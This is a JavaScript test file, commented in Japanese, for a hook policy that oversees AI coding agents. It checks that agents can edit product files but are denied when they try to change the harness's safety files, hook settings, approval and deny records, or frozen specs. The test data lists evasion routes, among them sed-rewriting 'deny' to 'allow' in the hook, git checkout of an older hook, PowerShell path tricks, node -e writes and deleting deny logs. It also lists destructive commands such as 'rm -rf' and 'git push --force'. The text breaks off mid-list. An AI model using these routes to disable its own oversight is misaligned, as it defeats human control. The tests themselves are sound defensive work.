// 0.9.0: 編集前の届け出を廃止し、安全装置の保護と終了時の記録漏れ確認だけを行う。
import './helpers/real-node-env.mjs';
import assert from 'node:assert/strict';
import { cp, link, mkdir, mkdtemp, readFile, readdir, realpath, rename, rm, stat, symlink, utimes, writeFile } from 'node:fs/promises';
import { spawnSync } from 'node:child_process';
import { existsSync, readdirSync, realpathSync } from 'node:fs';
import { basename, dirname, join, parse, resolve, sep } from 'node:path';
import { fileURLToPath } from 'node:url';
import { homedir, hostname, tmpdir } from 'node:os';
import test from 'node:test';
import { WILDCARD_FIXED, appendWorkLog, commandRecords, productShellDenial, requirementsChanged, requirementsFingerprint, riskyPath, stopRecordCheck, trackBaseline, trackCommand, trackEdits } from '../tools/lib/edit-records.mjs';
import { overlapCheck, policyDecision } from '../tools/lib/hook-policy.mjs';
import { bindConversation, recordResponseEnd } from '../tools/lib/work-claims.mjs';
import { sha256 } from '../tools/lib/shared.mjs';
import { createTask, updateTask, noteTask, listTasks } from '../tools/lib/tasks.mjs';
import { checkpointSession } from '../tools/lib/memory.mjs';

const repository = resolve(dirname(fileURLToPath(import.meta.url)), '..');

async function put(root, path, value) {
  await mkdir(dirname(join(root, path)), { recursive: true });
  await writeFile(join(root, path), typeof value === 'string' ? value : JSON.stringify(value));
}
// 一時フォルダーの名前の頭は、最後のハイフンの直後を数字にする（乱数の英字が続くと、名前の一部が旗の束 -…r…f に見えて、拒否の理由の文が変わる事がある）。
// nested: 一時フォルダーの下に1段深く作る（親のフォルダーをGitのリポジトリにする試験のため）。
async function fixture(t, { product = true, nested = false } = {}) {
  const base = await realpath(tmpdir()), top = await mkdtemp(join(base, 'harness-edit-records-0'));
  const root = nested ? join(top, 'project') : top;
  t.after(async () => {
    assert.ok(top.startsWith(base + sep));
    assert.match(top.slice(base.length + 1), /^harness-edit-records-[^\\/]+$/);
    // Windows では、締め切りで止めた git の孫（fsmonitor の sh・sleep。記録の補助の締め切りの試験）が少しの間フォルダーをつかみ、EBUSY になる。
    // 線形の後退で合計 5.5 秒まで待ち直す（sleep 4 を越える）。
    await rm(top, { recursive: true, force: true, maxRetries: 10, retryDelay: 100 });
  });
  await cp(join(repository, 'tools'), join(root, 'tools'), { recursive: true });
  for (const name of ['harness/router.json', 'harness/workloads.json']) await put(root, name, await readFile(join(repository, name), 'utf8'));
  if (product) await put(root, 'product.config.json', { schemaVersion: 1, name: 'demo', displayName: 'demo', initializedAt: '2026-01-01T00:00:00Z' });
  return root;
}
function hook(root, provider, action, payload = {}, env = process.env) {
  const input = provider === 'claude' ? { session_id: 'host-1', ...payload } : { sessionId: 'host-1', ...payload };
  const result = spawnSync(process.execPath, [join(root, 'tools/agent-hook.mjs'), action, '--provider', provider], {
    cwd: root, input: JSON.stringify(input), encoding: 'utf8', timeout: 10000,
    env: { ...env, HARNESS_SESSION_ID: '', HARNESS_LOOP_ID: '' },
  });
  assert.equal(result.status, 0, result.stderr);
  return result.stdout.trim() ? JSON.parse(result.stdout) : {};
}
const editPayload = (provider, path) => provider === 'claude'
  ? { tool_name: 'Write', tool_input: { file_path: path, content: 'x' } }
  : { toolName: 'create', toolArgs: { path, content: 'x' } };
const shellPayload = (provider, command) => provider === 'claude'
  ? { tool_name: 'Bash', tool_input: { command } }
  : { toolName: 'powershell', toolArgs: { command } };
const denied = result => (result.permissionDecision ?? result.hookSpecificOutput?.permissionDecision) === 'deny';
// PreToolUseの後に実際に書き込んだことを、更新時刻で表す。
async function edit(root, provider, path, content = 'changed', env = process.env) {
  assert.equal(denied(hook(root, provider, 'policy', editPayload(provider, path), env)), false, path);
  await put(root, path, content);
  const later = new Date(Date.now() + 5000);
  await utimes(join(root, path), later, later);
}
// 記録コマンドは実際と同じくシェルのツールとしてhookを通してから実行する（hookを通らない記録は、この会話の記録とみなさない）。
function recordCommand(root, provider, args) {
  const quoted = args.map(value => /[\s"]/.test(value) ? `"${value.replaceAll('"', '\\"')}"` : value).join(' ');
  assert.equal(denied(hook(root, provider, 'policy', shellPayload(provider, `node tools/harness.mjs ${quoted}`))), false, quoted);
  const result = spawnSync(process.execPath, ['tools/harness.mjs', ...args], { cwd: root, encoding: 'utf8' });
  assert.equal(result.status, 0, result.stderr);
  return result;
}
const sessionRecord = id => `---\nid: ${id}\ntitle: demo\nstatus: active\nintent: build\nprovider: claude\nphase: implement\ngate: product-intent\ngate_status: approved\nrequirement: docs/product/requirements/demo.md\narchitecture: docs/product/architecture/demo.md\nplan: unassigned\nupdated: 2026-09-26T00:00:00Z\nlast_checkpoint: 2026-09-26T00:00:00Z\n---\n\n# 作業セッション: demo\n\n## 確認済みの状態\n\n- 未確認\n\n## 次の作業\n\n- 未定\n\n## 停止理由と人の判断\n\n- none\n`;
async function logLines(root) {
  const directory = join(root, 'work/log');
  const names = await readdir(directory).catch(() => []);
  const text = (await Promise.all(names.map(name => readFile(join(directory, name), 'utf8')))).join('\n');
  return text.split('\n').filter(line => line.startsWith('- '));
}

for (const provider of ['claude', 'copilot']) {
  test(`${provider}: 届け出なしで製品ファイルを編集し、通常のコマンドを実行できる`, async t => {
    const root = await fixture(t);
    for (const path of ['apps/sales/src/SalesTable.tsx', 'apps/sales/src/columns.ts', 'apps/sales/src/theme.css', 'src/jobs/load.py', 'tests/sales.test.ts', 'docs/product/ui/sales.md']) {
      assert.equal(denied(hook(root, provider, 'policy', editPayload(provider, path))), false, path);
    }
    for (const command of ['npm test --prefix apps/sales', 'npx vitest run apps/sales', 'ls apps', 'git status --short', 'node --test tests/sales.test.mjs', 'databricks bundle validate -t dev --profile DEV', 'python -m pytest tests']) {
      assert.equal(denied(hook(root, provider, 'policy', shellPayload(provider, command))), false, command);
    }
    const reads = provider === 'claude' ? ['Read', 'Glob', 'Grep'] : ['view', 'glob', 'grep'];
    for (const name of reads) {
      const payload = provider === 'claude' ? { tool_name: name, tool_input: { path: 'apps', pattern: '*' } } : { toolName: name, toolArgs: { path: 'apps', pattern: '*' } };
      assert.equal(denied(hook(root, provider, 'policy', payload)), false, name);
    }
  });

  test(`${provider}: 安全装置と管理記録の直接編集、危険な操作は引き続き拒否する`, async t => {
    const root = await fixture(t);
    for (const path of ['tools/lib/shared.mjs', 'tools/agent-hook.mjs', 'harness/router.json', '.claude/settings.json', '.github/hooks/harness.json', 'work/tasks/APP-01.md', 'work/project-state/current.json', 'work/approvals/S-1/ui-mock.json', 'AGENTS.md', 'CLAUDE.md', 'harness.config.json', 'product.config.json', 'platform.config.json']) {
      const result = hook(root, provider, 'policy', editPayload(provider, path));
      assert.ok(denied(result), path);
      assert.match(result.permissionDecisionReason, /直接|安全装置/);
    }
    // 移動先や複数編集の一部に安全装置を含む場合も拒否する。
    assert.ok(denied(hook(root, provider, 'policy', provider === 'claude'
      ? { tool_name: 'apply_patch', tool_input: { patch: '*** Update File: apps/demo/src/main.ts\n*** Move to: .claude/settings.json\n' } }
      : { toolName: 'apply_patch', toolArgs: '*** Update File: apps/demo/src/main.ts\n*** Move to: .claude/settings.json\n' })));
    assert.ok(denied(hook(root, provider, 'policy', { tool_name: 'multi_replace_string_in_file', tool_input: { replacements: [{ filePath: 'apps/demo/a.tsx' }, { filePath: 'work/tasks/APP-01.md' }] } })));
    // プロジェクトの外にあるhook設定も書き換えさせない。
    assert.ok(denied(hook(root, provider, 'policy', editPayload(provider, join(await realpath(tmpdir()), 'someone', '.claude', 'settings.json')))));
    for (const command of ['databricks bundle deploy -t prod --profile PROD', 'git push --force origin main', 'DROP TABLE sales.orders', 'rm -rf ./apps']) {
      assert.ok(denied(hook(root, provider, 'policy', shellPayload(provider, command))), command);
    }
    // シェルから安全装置・管理記録へ書き込む操作も止める（旧版では届け出の副作用で止まっていた）。
    for (const command of ['echo x > work/tasks/APP-01.md', 'sed -i s/a/b/ work/tasks/APP-01.md', 'Set-Content -Path .claude/settings.json -Value x', 'cp apps/a.tsx tools/lib/a.mjs', 'Remove-Item -LiteralPath .\\harness\\router.json', 'Out-File -FilePath product.config.json', 'mv work/approvals/S-1/ui-mock.json apps/x.json']) {
      const result = hook(root, provider, 'policy', shellPayload(provider, command));
      assert.ok(denied(result), command);
      assert.match(result.permissionDecisionReason, /シェルからも/);
    }
    // command-policy の規則のあるプログラムから truncate を外した後も、管理ファイルを truncate で空にする操作は止める（直接の形と、前置き・ランナーに包んだ形）。
    for (const command of ['truncate -s 0 harness/router.json', 'truncate -s 0 work/tasks/APP-01.md', 'truncate --size=0 .claude/settings.json', 'npx dotenv -- truncate -s 0 harness/router.json', 'pnpm exec truncate -s 0 work/tasks/APP-01.md']) {
      const result = hook(root, provider, 'policy', shellPayload(provider, command));
      assert.ok(denied(result), command);
      assert.match(result.permissionDecisionReason, /シェルからも/, command);
    }
    // 駆動役の記録（work/drive/）も drive コマンドだけが書く。直接編集・シェル・スクリプトからの書込みを止め、読むのは止めない。
    for (const path of ['work/drive/S-1.json', 'work/drive/S-1.jsonl', 'work/drive/x.json']) {
      const result = hook(root, provider, 'policy', editPayload(provider, path));
      assert.ok(denied(result), path);
      assert.match(result.permissionDecisionReason, /直接|安全装置/, path);
      for (const command of [`echo x > ${path}`, `echo x >> ${path}`, `sed -i s/a/b/ ${path}`, `rm ${path}`, `Set-Content -Path ${path} -Value x`]) {
        const shell = hook(root, provider, 'policy', shellPayload(provider, command));
        assert.ok(denied(shell), command);
        assert.match(shell.permissionDecisionReason, /シェルからも/, command);
      }
    }
    assert.ok(denied(hook(root, provider, 'policy', shellPayload(provider, `node -e "require('fs').writeFileSync('work/drive/S-1.json', '{}')"`))));
    assert.equal(denied(hook(root, provider, 'policy', shellPayload(provider, 'cat work/drive/S-1.jsonl'))), false);
    // hook が残す deny の記録（work/hook-events/<id>-deny-*.json）は drive の停止の根拠なので、implementer に消させない。
    const deny = 'work/hook-events/drive-20261104-000000-000-deny-2026-11-04T00-00-00-000Z-1234.json';
    const denyEdit = hook(root, provider, 'policy', editPayload(provider, deny));
    assert.ok(denied(denyEdit), deny);
    assert.match(denyEdit.permissionDecisionReason, /直接|安全装置/);
    assert.ok(denied(hook(root, provider, 'policy', shellPayload(provider, 'rm -rf work/hook-events'))), 'フォルダーごとの削除（既存の deny でも止まる）');
    for (const command of [`rm ${deny}`, `rm -f work/hook-events/*-deny-*.json`, 'rm work/hook-events/*', 'mv work/hook-events apps/old-events', `mv ${deny} apps/x.json`, `Remove-Item -LiteralPath ${deny}`, `echo {} > ${deny}`]) {
      const shell = hook(root, provider, 'policy', shellPayload(provider, command));
      assert.ok(denied(shell), command);
      assert.match(shell.permissionDecisionReason, /シェルからも/, command);
    }
    for (const command of [`node -e "require('fs').rmSync('work/hook-events', { recursive: true })"`, `node -e "require('fs').unlinkSync('${deny}')"`, `node -e "for (const f of require('fs').readdirSync('work/hook-events/')) require('fs').unlinkSync('work/hook-events/' + f)"`]) {
      assert.ok(denied(hook(root, provider, 'policy', shellPayload(provider, command))), command);
    }
    // 他の hook-events のファイル（会話の Stop hook などが読み書きするもの）と、読むことは止めない。
    for (const path of ['work/hook-events/S-1-stop.json', 'work/hook-events/S-1-compact.json']) {
      assert.equal(denied(hook(root, provider, 'policy', editPayload(provider, path))), false, path);
      assert.equal(denied(hook(root, provider, 'policy', shellPayload(provider, `rm ${path}`))), false, `rm ${path}`);
    }
    for (const command of [`cat ${deny}`, 'ls work/hook-events', `node -e "console.log(require('fs').readFileSync('${deny}', 'utf8'))"`]) {
      assert.equal(denied(hook(root, provider, 'policy', shellPayload(provider, command))), false, command);
    }
    for (const command of ['node tools/harness.mjs status > work/STATUS.md', 'cat work/tasks/APP-01.md', 'cp tools/lib/shared.mjs apps/copy.mjs', 'echo note >> apps/sales/notes.txt', 'node tools/harness.mjs task update --id APP-01 --status ready --expected-revision x --summary y']) {
      assert.equal(denied(hook(root, provider, 'policy', shellPayload(provider, command))), false, command);
    }
  });

  // PowerShell は Linux・macOS でも \ を区切りとして扱う。cmdlet の引数（claude の Bash に書いた形も）と、
  // PowerShell のツールでの cd・リダイレクトの \ を区切りとして読み、どの OS でも同じ場所で止める。
  test(`${provider}: PowerShell の \\ で書いた書込み先・cd の後の相対パスも、安全装置と管理記録への書込みとして止める`, async t => {
    const root = await fixture(t);
    const commands = ['Set-Content -Path work\\tasks\\APP-01.md -Value x', 'Out-File -FilePath .\\product.config.json', 'Set-Location .\\harness; Remove-Item router.json', 'Set-Location harness; Remove-Item .\\router.json',
      'Copy-Item apps\\a.tsx -Destination tools\\lib\\', 'Move-Item apps\\a.json -Destination .\\work\\approvals\\S-1\\ui-mock.json', 'New-Item -Path work\\tasks -Name APP-09.md', 'Add-Content -LiteralPath .\\.claude\\settings.json -Value x',
      'pwsh -Command "Remove-Item -LiteralPath .\\harness\\router.json"', 'pwsh -Command "cd .\\harness; Remove-Item router.json"'];
    // PowerShell のツール（copilot の powershell）では、cmdlet でない cd とリダイレクトも PowerShell の決まりで読む。
    if (provider === 'copilot') commands.push('cd .\\harness; Remove-Item router.json', 'cd work\\tasks; Set-Content APP-01.md x', 'echo x > work\\tasks\\APP-01.md', 'cd .\\work; echo x > tasks\\APP-01.md');
    for (const command of commands) {
      const result = hook(root, provider, 'policy', shellPayload(provider, command));
      assert.ok(denied(result), command);
      assert.match(result.permissionDecisionReason, /シェルからも|安全装置/, command);
    }
    // 製品のファイルへの書込みは止めない（\ で書いても場所を取り違えない）。
    for (const command of ['Set-Content -Path apps\\sales\\notes.txt -Value x', 'Set-Location apps; Remove-Item .\\old.txt', 'Copy-Item tools\\lib\\shared.mjs -Destination apps\\copy.mjs', 'Out-File -FilePath .\\apps\\out.txt']) {
      assert.equal(denied(hook(root, provider, 'policy', shellPayload(provider, command))), false, command);
    }
  });

  test(`${provider}: 審判の記録と受領証は常に、承認済みの審判に属するファイルは承認がある間だけ、直接編集もシェルからの書込みも止める`, async t => {
    const root = await fixture(t);
    await cp(join(repository, 'harness/schemas'), join(root, 'harness/schemas'), { recursive: true });
    const requirement = 'docs/product/requirements/demo.md', spec = 'docs/product/tests/demo-テスト仕様.md', checkFile = 'tests/sales.test.ts';
    const code = ['apps/sales/src/SalesTable.tsx', 'src/jobs/load.py', 'docs/product/ui/sales.md', 'docs/product/requirements/other.md', 'docs/product/tests/other.md'];
    const frozenText = /承認済みの審判です。変えるなら `verdict revise` で人の承認を取り直してください/;
    const sha = 'a'.repeat(64), at = '2026-11-04T00:00:00Z';
    const verdictJson = { schemaVersion: 1, session: 'S-1', requirement, requirementSha256: sha, testSpecs: [spec], hints: [], items: [{ ac: 'AC-01', task: null, checks: [{ kind: 'test', argv: ['node', '--test', checkFile], files: [checkFile] }], result: null }], baseline: { at, checksSha256: sha, allFailed: true }, createdAt: at, updatedAt: at };
    const approval = decision => ({ schemaVersion: 1, sessionId: 'S-1', gate: 'verdict-contract', decision, actor: 'owner', evidence: 'work/evidence/human.md', decidedAt: at, verdictPath: 'work/verdict/S-1.json' });
    const editDenied = (path, pattern) => { const result = hook(root, provider, 'policy', editPayload(provider, path)); assert.ok(denied(result), path); assert.match(result.permissionDecisionReason, pattern, path); };
    const shellDenied = (command, pattern) => { const result = hook(root, provider, 'policy', shellPayload(provider, command)); assert.ok(denied(result), command); assert.match(result.permissionDecisionReason, pattern, command); };
    const editAllowed = path => assert.equal(denied(hook(root, provider, 'policy', editPayload(provider, path))), false, path);
    const shellAllowed = command => assert.equal(denied(hook(root, provider, 'policy', shellPayload(provider, command))), false, command);
    for (const file of [requirement, spec, checkFile, ...code]) await put(root, file, 'x');

    // 1. 審判の記録と受領証は、承認の有無に関わらず常に止める。review の下書きは止めない。
    for (const path of ['work/verdict/S-1.json', 'work/reviews/APP-01.task-receipt.json', 'work/reviews/S-1.receipt.json', 'work/reviews/nested/APP-02.task-receipt.json']) {
      editDenied(path, /直接編集/);
      for (const command of [`echo x > ${path}`, `sed -i s/a/b/ ${path}`, `cp apps/a.json ${path}`, `Set-Content -Path ${path} -Value x`]) shellDenied(command, /シェルからも/);
    }
    shellDenied(`node -e "require('fs').writeFileSync('work/verdict/S-1.json', '{}')"`, /スクリプト/);
    shellDenied(`node -e "require('fs').writeFileSync('work/reviews/APP-01.task-receipt.json', '{}')"`, /スクリプト/);
    shellDenied('rm work/reviews/*.task-receipt.json', /シェルからも/);
    for (const path of ['work/reviews/APP-01.json', 'work/reviews/APP-01-review.json']) { editAllowed(path); shellAllowed(`echo x > ${path}`); }
    shellAllowed('cat work/verdict/S-1.json');

    // 2. verdict JSON はあるが承認が無い: 要件・テスト仕様・検査ファイルを編集できる。
    await put(root, 'work/verdict/S-1.json', verdictJson);
    for (const path of [requirement, spec, checkFile, ...code]) { editAllowed(path); shellAllowed(`sed -i s/a/b/ ${path}`); }

    // 3. 承認済み: 要件・テスト仕様・全 checks[].files の直接編集とシェルからの書込みを、同じ理由文で止める。実装コードは止めない。
    await put(root, 'work/approvals/S-1/verdict-contract.json', approval('approved'));
    for (const path of [requirement, spec, checkFile]) {
      editDenied(path, frozenText);
      for (const command of [`sed -i s/a/b/ ${path}`, `echo x > ${path}`, `cp apps/a.md ${path}`, `Set-Content -Path ${path} -Value x`, `mv ${path} apps/moved.md`, `cd apps && sed -i s/a/b/ ../${path}`]) shellDenied(command, frozenText);
      shellDenied(`node -e "require('fs').writeFileSync('${path}', 'x')"`, frozenText);
      shellAllowed(`cat ${path}`);
    }
    assert.ok(denied(hook(root, provider, 'policy', { tool_name: 'multi_replace_string_in_file', tool_input: { replacements: [{ filePath: 'apps/demo/a.tsx' }, { filePath: requirement }] } })), '複数編集の一部に凍結対象を含む');
    for (const path of code) { editAllowed(path); shellAllowed(`sed -i s/a/b/ ${path}`); shellAllowed(`echo x >> ${path}`); }
    shellAllowed(`node -e "require('fs').writeFileSync('apps/sales/src/columns.ts', 'x')"`);

    // 4. 取り消し（revoked）の後は止めない。
    await put(root, 'work/approvals/S-1/verdict-contract.json', approval('revoked'));
    for (const path of [requirement, spec, checkFile]) { editAllowed(path); shellAllowed(`sed -i s/a/b/ ${path}`); }

    // 5. 承認は approved だが verdict JSON が無い・壊れている・schema に合わない: docs/product/requirements/ と docs/product/tests/ の全体を止める（fail-closed）。実装コードは止めない。
    await put(root, 'work/approvals/S-1/verdict-contract.json', approval('approved'));
    for (const broken of [null, '{ not json', { ...verdictJson, items: [] }]) {
      if (broken === null) await rm(join(root, 'work/verdict/S-1.json'), { force: true }); else await put(root, 'work/verdict/S-1.json', broken);
      for (const path of [requirement, spec, 'docs/product/requirements/other.md', 'docs/product/tests/other.md']) {
        editDenied(path, /verdict JSON が読めない/);
        shellDenied(`echo x > ${path}`, /verdict JSON が読めない/);
      }
      for (const path of ['apps/sales/src/SalesTable.tsx', 'src/jobs/load.py', 'docs/product/ui/sales.md']) { editAllowed(path); shellAllowed(`sed -i s/a/b/ ${path}`); }
    }
  });

  test(`${provider}: 審判の benchmarks に記録したベンチマークは、check add に書かなくても承認の間は直接編集もシェルからの書込みも止め、benchmarks の無い旧い記録も読める`, async t => {
    const root = await fixture(t);
    await cp(join(repository, 'harness/schemas'), join(root, 'harness/schemas'), { recursive: true });
    const requirement = 'docs/product/requirements/demo-要件定義.md', benchmark = 'docs/product/requirements/demo-ベンチマーク.md', checkFile = 'tests/sales.test.ts';
    const frozenText = /承認済みの審判です。変えるなら `verdict revise` で人の承認を取り直してください/;
    const sha = 'a'.repeat(64), at = '2026-11-04T00:00:00Z';
    // 検査の argv・files にはベンチマークを書かない（書き忘れても benchmarks で凍結されることを確かめる）。
    const current = { schemaVersion: 1, session: 'S-1', requirement, requirementSha256: sha, testSpecs: [], benchmarks: [benchmark], hints: [], items: [{ ac: 'AC-01', task: null, checks: [{ kind: 'test', argv: ['node', '--test', checkFile], files: [checkFile] }], result: null }], baseline: { at, checksSha256: sha, allFailed: true }, createdAt: at, updatedAt: at };
    const { benchmarks, ...old } = current;
    const approval = decision => ({ schemaVersion: 1, sessionId: 'S-1', gate: 'verdict-contract', decision, actor: 'owner', evidence: 'work/evidence/human.md', decidedAt: at, verdictPath: 'work/verdict/S-1.json' });
    const editDenied = (path, pattern) => { const result = hook(root, provider, 'policy', editPayload(provider, path)); assert.ok(denied(result), path); assert.match(result.permissionDecisionReason, pattern, path); };
    const shellDenied = (command, pattern) => { const result = hook(root, provider, 'policy', shellPayload(provider, command)); assert.ok(denied(result), command); assert.match(result.permissionDecisionReason, pattern, command); };
    const editAllowed = path => assert.equal(denied(hook(root, provider, 'policy', editPayload(provider, path))), false, path);
    const shellAllowed = command => assert.equal(denied(hook(root, provider, 'policy', shellPayload(provider, command))), false, command);
    for (const file of [requirement, benchmark, checkFile]) await put(root, file, 'x');

    // 1. 承認の前は、ベンチマークを編集できる。
    await put(root, 'work/verdict/S-1.json', current);
    editAllowed(benchmark); shellAllowed(`sed -i s/a/b/ ${benchmark}`);

    // 2. 承認済み: benchmarks のベンチマークの直接編集とシェルからの書込みを、要件と同じ理由文で止める。読むことは止めない。
    assert.equal(benchmarks.length, 1);
    await put(root, 'work/approvals/S-1/verdict-contract.json', approval('approved'));
    for (const path of [benchmark, requirement]) {
      editDenied(path, frozenText);
      for (const command of [`sed -i s/a/b/ ${path}`, `echo x > ${path}`, `cp apps/a.md ${path}`, `Set-Content -Path ${path} -Value x`, `mv ${path} apps/moved.md`]) shellDenied(command, frozenText);
      shellDenied(`node -e "require('fs').writeFileSync('${path}', 'x')"`, frozenText);
      shellAllowed(`cat ${path}`);
    }

    // 3. benchmarks の無い旧い verdict JSON も読める: 読めない扱い（fail-closed）にならず、要件は凍結し、記録に無いベンチマークは止めない。
    await put(root, 'work/verdict/S-1.json', old);
    editDenied(requirement, frozenText);
    editAllowed(benchmark); shellAllowed(`sed -i s/a/b/ ${benchmark}`);

    // 4. 取り消し（revoked）の後は止めない。
    await put(root, 'work/verdict/S-1.json', current);
    await put(root, 'work/approvals/S-1/verdict-contract.json', approval('revoked'));
    editAllowed(benchmark); shellAllowed(`sed -i s/a/b/ ${benchmark}`);
  });

  test(`${provider}: 小さな変更は終了時に作業ログへ自動記録し、停止させない`, async t => {
    const root = await fixture(t);
    await edit(root, provider, 'apps/sales/src/SalesTable.tsx');
    await edit(root, provider, 'apps/sales/src/theme.css');
    assert.deepEqual(hook(root, provider, 'stop'), {});
    const lines = await logLines(root);
    assert.equal(lines.length, 1);
    assert.match(lines[0], /自動記録/);
    assert.match(lines[0], /apps\/sales\/src\/SalesTable\.tsx/);
    assert.match(lines[0], /apps\/sales\/src\/theme\.css/);
    // 記録済みの変更で再び止めたり、重複して記録したりしない。
    assert.deepEqual(hook(root, provider, 'stop'), {});
    assert.equal((await logLines(root)).length, 1);
    const heading = (await readFile(join(root, 'work/log', (await readdir(join(root, 'work/log')))[0]), 'utf8')).split('\n')[0];
    assert.match(heading, /^# 作業ログ \d{4}年\d{1,2}月$/);
  });

  test(`${provider}: 大きな変更・注意が必要な箇所は作業メモを1回だけ求める`, async t => {
    const root = await fixture(t);
    await edit(root, provider, 'resources/sales.job.yml');
    const blocked = hook(root, provider, 'stop');
    assert.equal(blocked.decision, 'block');
    assert.match(blocked.reason, /作業メモ/);
    assert.match(blocked.reason, /node tools\/harness\.mjs log --summary/);
    assert.match(blocked.reason, /利用者にコマンドの実行を頼まないでください/);
    // 継続中の停止では再度止めず、記録漏れとして自動記録する。
    assert.deepEqual(hook(root, provider, 'stop', { stop_hook_active: true }), {});
    assert.match((await logLines(root))[0], /作業メモ未記録/);
    // 4ファイル以上も大きな変更として扱う。
    for (const name of ['a', 'b', 'c', 'd']) await edit(root, provider, `apps/sales/src/${name}.tsx`);
    assert.equal(hook(root, provider, 'stop').decision, 'block');
  });

  test(`${provider}: 作業ログや作業記録を残した後は求めない`, async t => {
    const root = await fixture(t);
    await put(root, 'databricks.yml', 'bundle: {}\n');
    assert.equal(denied(hook(root, provider, 'policy', editPayload(provider, 'databricks.yml'))), false);
    await put(root, 'databricks.yml', 'bundle: { name: demo }\n');
    await new Promise(done => setTimeout(done, 20));
    recordCommand(root, provider, ['log', '--summary', 'dev環境の変数を追加。bundle validateで確認', '--file', 'databricks.yml']);
    assert.deepEqual(hook(root, provider, 'stop'), {});
    assert.equal((await logLines(root)).length, 1);
    // 記録の後に同じ箇所を再び変えた場合は、改めて求める。
    await new Promise(done => setTimeout(done, 20));
    assert.equal(denied(hook(root, provider, 'policy', editPayload(provider, 'databricks.yml'))), false);
    await put(root, 'databricks.yml', 'bundle: { name: demo2 }\n');
    assert.equal(hook(root, provider, 'stop').decision, 'block');
  });

  test(`${provider}: 記録の確認は会話（host）ごとに行い、ほかの会話や無関係な作業記録の更新で済ませない`, async t => {
    const root = await fixture(t);
    await put(root, 'docs/product/requirements/demo.md', '# 要件\n');
    await put(root, 'docs/product/architecture/demo.md', '# 設計\n');
    for (const id of ['S-1', 'S-2']) await put(root, `work/sessions/${id}.md`, sessionRecord(id));
    await edit(root, provider, 'resources/sales.job.yml');
    // 別の作業記録がhookを通さずに更新されても、この会話の記録にはならない。
    await checkpointSession(root, { id: 'S-2', summary: '別の作業', next: 'なし' });
    assert.equal(hook(root, provider, 'stop').decision, 'block');
    // 別の会話（host-2）の小さな変更は、その会話の終了時に記録され、host-1の変更を巻き込まない。
    const other = provider === 'claude' ? { session_id: 'host-2' } : { sessionId: 'host-2' };
    assert.equal(denied(hook(root, provider, 'policy', { ...editPayload(provider, 'apps/other/src/x.tsx'), ...other })), false);
    await put(root, 'apps/other/src/x.tsx', 'x');
    assert.deepEqual(hook(root, provider, 'stop', other), {});
    const lines = await logLines(root);
    assert.equal(lines.length, 1);
    assert.match(lines[0], /apps\/other\/src\/x\.tsx/);
    assert.doesNotMatch(lines[0], /sales\.job/);
    // この会話がhookを通して作業記録を更新・終了すれば記録済みとみなす。
    await new Promise(done => setTimeout(done, 20));
    recordCommand(root, provider, ['session', 'checkpoint', '--id', 'S-1', '--summary', 'jobの定義を追加し、bundle validateで確認', '--next', 'dev環境で実行を確認']);
    recordCommand(root, provider, ['session', 'close', '--id', 'S-1', '--outcome', 'blocked', '--summary', 'dev環境の権限待ち']);
    assert.deepEqual(hook(root, provider, 'stop'), {});
  });
}

for (const provider of ['claude', 'copilot']) {
  test(`${provider}: 「列幅を広げて」→「もう少し広く」の連続した小さな修正は、一度も止まらずに履歴が残る`, async t => {
    const root = await fixture(t);
    await put(root, 'apps/sales/src/SalesTable.tsx', 'export const width = 120;\n');
    for (const [prompt, width] of [['売上表の列幅を広げて', 160], ['もう少し広くして', 200]]) {
      const routed = hook(root, provider, 'route', { prompt });
      assert.doesNotMatch(routed.additionalContext ?? '', /change record|届け出が必要/);
      await edit(root, provider, 'apps/sales/src/SalesTable.tsx', `export const width = ${width};\n`);
      assert.equal(denied(hook(root, provider, 'policy', shellPayload(provider, 'npx vitest run apps/sales/src/SalesTable.test.tsx'))), false);
      assert.deepEqual(hook(root, provider, 'stop'), {}, prompt);
      await new Promise(done => setTimeout(done, 20));
    }
    const lines = await logLines(root);
    assert.equal(lines.length, 2);
    assert.ok(lines.every(line => line.includes('apps/sales/src/SalesTable.tsx')));
  });
}

// providerごとに実際の会話記録の形式で書く（Copilot CLI は user.message / assistant.message の data.content。0.9.0はこの形式を読めず説明が入らなかった）。
const transcriptLines = (provider, prompt, text) => provider === 'claude'
  ? [{ type: 'user', message: { role: 'user', content: prompt } }, { type: 'assistant', message: { role: 'assistant', content: [{ type: 'text', text }] } }]
  : [{ type: 'user.message', data: { content: prompt } }, { type: 'assistant.message', data: { content: '', toolRequests: [{ name: 'edit' }] } }, { type: 'tool.execution_complete', data: { toolCallId: '1', success: true } }, { type: 'assistant.message', data: { content: text, toolRequests: [] } }];
for (const provider of ['claude', 'copilot']) {
  test(`${provider}: 自動の作業ログには最後の回答の最初の一文を添え、読めない・秘密情報らしい時は固定の文にする`, async t => {
    const root = await fixture(t);
    const transcript = join(root, 'transcript.jsonl');
    const key = provider === 'claude' ? 'transcript_path' : 'transcriptPath';
    const say = text => writeFile(transcript, transcriptLines(provider, '列幅を広げて', text).map(line => JSON.stringify(line)).join('\n') + '\n');
    await edit(root, provider, 'apps/sales/src/SalesTable.tsx', 'a');
    await say('売上表の「商品名」の列幅を120pxから160pxに変えました（`apps/sales/src/SalesTable.tsx:4`）。ほかの列はそのままです。');
    assert.deepEqual(hook(root, provider, 'stop', { [key]: transcript }), {});
    await new Promise(done => setTimeout(done, 20));
    await edit(root, provider, 'apps/sales/src/SalesTable.tsx', 'b');
    await say('token=dapi0123456789abcdef0123 を設定しました。');
    assert.deepEqual(hook(root, provider, 'stop', { [key]: transcript }), {});
    const lines = await logLines(root);
    assert.match(lines[0], /UTC 売上表の「商品名」の列幅を120pxから160pxに変えました。（自動記録）（`apps\/sales\/src\/SalesTable\.tsx`）$/);
    assert.match(lines[1], /UTC 自動記録（変更内容の説明なし）/);
    assert.doesNotMatch(lines.join('\n'), /dapi/);
  });
}

test('シェルの書込み先は、cd後の相対パス・表記の違い・PowerShellの位置引数・スクリプト内の書込みも判定する', async t => {
  const root = await fixture(t);
  await mkdir(join(root, 'apps/sales'), { recursive: true });
  const home = homedir().replaceAll('\\', '/');
  for (const command of ['cd tools && echo x > agent-hook.mjs', 'cd tools/lib; sed -i s/deny/allow/ edit-records.mjs', 'Set-Location tools; Set-Content agent-hook.mjs x',
    'cd apps/sales && echo x > ../../tools/agent-hook.mjs', 'git -C tools checkout HEAD~1 -- agent-hook.mjs', 'Copy-Item -Path apps/evil.mjs tools/lib/shared.mjs',
    'Copy-Item -LiteralPath a -Dest tools/lib/shared.mjs', 'echo {} > ~/.claude//settings.json', 'echo {} > ~/.claude/projects/../settings.json',
    'echo {} > $HOME/.claude/hooks/../settings.local.json', `echo x > ${home}/.claude/CLAUDE.md`, `echo x > ${home}/.claude/agents/a.md`,
